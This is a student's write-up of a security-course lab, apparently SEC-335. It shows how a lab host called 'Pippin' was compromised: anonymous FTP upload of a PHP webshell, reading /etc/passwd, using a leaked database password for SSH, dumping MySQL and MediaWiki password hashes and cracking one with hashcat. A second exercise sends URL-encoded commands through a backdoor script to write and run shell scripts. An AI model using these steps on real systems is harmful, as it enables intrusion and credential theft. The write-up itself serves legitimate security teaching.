# Lab 7.1 - Exploiting Pippin

### Active Recon and Service Enumeration

 * open ports, services, versions

`nmap 10.0.5.25 -sV -Pn -p 1-65535 --open`

<img width="493" height="87" alt="image" src="https://github.com/user-attachments/assets/5462a2ef-f04f-4340-bd48-218dedd59f1d" />


* what was found:

  * 21/tcp - ftp - version vsftpd 3.0.2

  * 22/tcp - ssh - version OpenSSH 7.4

  * 80/tcp - http - Apache httpd 2.4.6


* we can access via port 80 on the web (10.0.5.25:80), ssh does not respond

<img width="834" height="565" alt="image" src="https://github.com/user-attachments/assets/35489310-f3ef-4736-9ab2-54ac0ff5839b" />

* ftp works with ftp username and no password

<img width="384" height="180" alt="image" src="https://github.com/user-attachments/assets/fa5204ad-00ee-4514-a8d2-141d48dd9fdb" />

### Remote Code Execution

* Upload a test file taking advantage of ftp's bad security config

* checking out possible directories to work in, lets bounce into uploads

<img width="288" height="71" alt="image" src="https://github.com/user-attachments/assets/eecf7058-cd8b-4f2c-a921-5424d36b0bd9" />

* change directory to host machine file
```
lcd /home/champuser/Downloads
!ls
```
<img width="454" height="34" alt="image" src="https://github.com/user-attachments/assets/4d405e90-fd9a-4b4a-abdc-4f82dd79bf49" />

* upload our pic

`put nydia_pic.webp /upload/nydia_pic.webp`

* tadah

<img width="1061" height="834" alt="image" src="https://github.com/user-attachments/assets/f77a2053-12c4-40a5-8dbd-6577d278340a" />

* lets try it with a [simple php file](https://gist.github.com/joswr1ght/22f40787de19d80d110b37fb79ac3985) that we put into week7

<img width="589" height="301" alt="image" src="https://github.com/user-attachments/assets/813a31ec-b97b-4b8e-9f32-71e8667bd771" />

```
lcd /home/champuser/SEC-335/week7
put webshell.php /upload/nydia_webshell.php
```

<img width="586" height="116" alt="image" src="https://github.com/user-attachments/assets/11cd50d3-55eb-430e-81dd-d3eca91ae8b5" />

* navigate to the file on the browser (10.0.5.25/upload/nydia_webshell.php)

* run an `cat /etc/passwd` command

<img width="923" height="598" alt="image" src="https://github.com/user-attachments/assets/05cccdb9-d59c-475f-aef9-39efc9cb7ac4" />


### Loot

* by leveraging a permissions issue in a misconfigured service, we should be able to find sensitive data

* from the / remote directory and SEC-335/week7 local directory:

   * use `get` to grab the LocalSettings.php file and move it to local host

`get LocalSettings.php LocalSettings.php`

* look around in the file and you'll find

<img width="235" height="116" alt="image" src="https://github.com/user-attachments/assets/f37f5aeb-ade1-420f-b617-50f93588de83" />

* using the compromised password on an ssh session, you're able to get into pippin!

<img width="635" height="267" alt="image" src="https://github.com/user-attachments/assets/39f93e95-76d1-4535-b729-2395a958099d" />

### Elevation

* via the webshell made before, execute some things to poke around in mysql

`mysql -u root -p1Tookie -e "SHOW DATABASES"`


<img width="147" height="107" alt="image" src="https://github.com/user-attachments/assets/adb1502e-5cb2-46b2-884b-1024f7241494" />

mysql -u root -p1Tookie --database=mysql -e "SHOW TABLES"

<img width="196" height="395" alt="image" src="https://github.com/user-attachments/assets/79353aaf-8e1c-46d9-88e2-786f06e9b23c" />

* poke around for the password hashes

`mysql -u root -p1Tookie --database=mysql -e "SELECT * FROM mysql.user;"`

<img width="954" height="139" alt="image" src="https://github.com/user-attachments/assets/a511e4dd-5aa2-4eb1-976d-7a4a7cc3f050" />

* this hash matches the password we already have cracked

<img width="813" height="59" alt="image" src="https://github.com/user-attachments/assets/98974708-e8bc-4a7e-a60d-6713ed1b736a" />

* lets zoom over to the mediawiki database instead

`mysql -u root -p1Tookie --database=mediawiki -e "SELECT user_name, user_password FROM mediawiki.user"`

<img width="1056" height="75" alt="image" src="https://github.com/user-attachments/assets/2b6a1151-0f05-4951-88ef-4e7e5acfadcf" />

* this is a PBKDF2-HMAC-SHA512 hash type which requires 12100 hash-mode in hashcat

* put Pippins hash into a file called hashPippin.txt but remove the following parts:
  * `:64:`
  * `:pbkdf2:`

* what should be left to put into hashcat:

`sha512:30000:7zMbdjXKrFDDq4CRF5q9ow==:49ImFWdWRVz2dCDsJPj+P0Xovz153VenjKk7npuK7u5xgo21IUh+eY0QH8fQxdH/Cjx3zxZyQcfNChAnP11GNg==`

* furkan gave the hint that it started with a lowercase p so we can cut rockyou down to only those options

`cat /home/champuser/rockyou.txt | grep -i "^p" > rockyouP.txt`

* then use hashcat against it

`hashcat -m 12100 hashPippin.txt -a 0 rockyouP.txt`

* ouch...brb

<img width="497" height="34" alt="image" src="https://github.com/user-attachments/assets/92915330-73a8-47db-a589-df91a0c9aef1" />

* all done!

<img width="1094" height="28" alt="image" src="https://github.com/user-attachments/assets/f401fbce-a946-4877-9fd7-d1d5b99fc74c" />


# Assignment 7.1 WebShells

### Preparation

* create a directory called webshells

* copy /usr/share/webshells/php/simple-backdoor.php to the directory

`/usr/share/webshells/php/simple-backdoor.php simple-backdoor.php`

<img width="530" height="317" alt="image" src="https://github.com/user-attachments/assets/d121fe33-7926-46e1-ae48-61953859ac6b" />

### PHP Web Server

* in command prompt run

`php -S 127.0.0.1:8090 -t .`


* in a browser, navigate to localhost:8090/simple-backdoor.php?cmd=cat+/etc/passwd

<img width="470" height="24" alt="image" src="https://github.com/user-attachments/assets/f8819db2-f465-4040-aa59-ce2250b40091" />

* test with some other commands

`ip a`

<img width="652" height="298" alt="image" src="https://github.com/user-attachments/assets/78ffed53-4aec-46b2-a508-22c5cb502719" />

`whoami`

<img width="702" height="123" alt="image" src="https://github.com/user-attachments/assets/95471847-cb41-421c-abef-4afce085c25b" />

* use `echo` to create a script.sh file that has an arbitrary command in it

`http://localhost:8090/simple-backdoor.php?cmd=echo+%22%23%21%2Fbin%2Fbash%0Awhoami%3E%2Fdev%2Fstdout%22+%3E+script.sh`

| Character | Encoded As | Why |
|-----------|------------|-----|
| ` ` (space) | `+` | URL standard for spaces in query params |
| `#` | `%23` | Hash/fragment identifier |
| `!` | `%21` | Special char |
| `/` | `%2F` | Path separator |
| `"` | `%22` | Quote |
| `\n` (newline) | `%0A` | Line break |
| `>` | `%3E` | Angle bracket |

* change script.sh to executable

`http://localhost:8090/simple-backdoor.php?cmd=chmod+%2Bx+script.sh`

* run the script.sh file

`http://localhost:8090/simple-backdoor.php?cmd=./script.sh`

<img width="725" height="106" alt="image" src="https://github.com/user-attachments/assets/b2f9569c-c5b6-46f7-9556-9377fc2ee516" />

* lets make it go to our html file

`http://localhost:8090/simple-backdoor.php?cmd=echo+%22%23%21%2Fbin%2Fbash%0Acat+index.html+%7C+cat%22+%3E+%2Ftmp%2Fscript.sh`

* make executable

`http://localhost:8090/simple-backdoor.php?cmd=chmod+%2Bx+%2Ftmp%2Fscript.sh`

* run new script

`http://localhost:8090/simple-backdoor.php?cmd=%2Ftmp%2Fscript.sh`

* wow!

<img width="793" height="188" alt="image" src="https://github.com/user-attachments/assets/57584959-c360-4196-878f-d7a0cb1ebad6" />

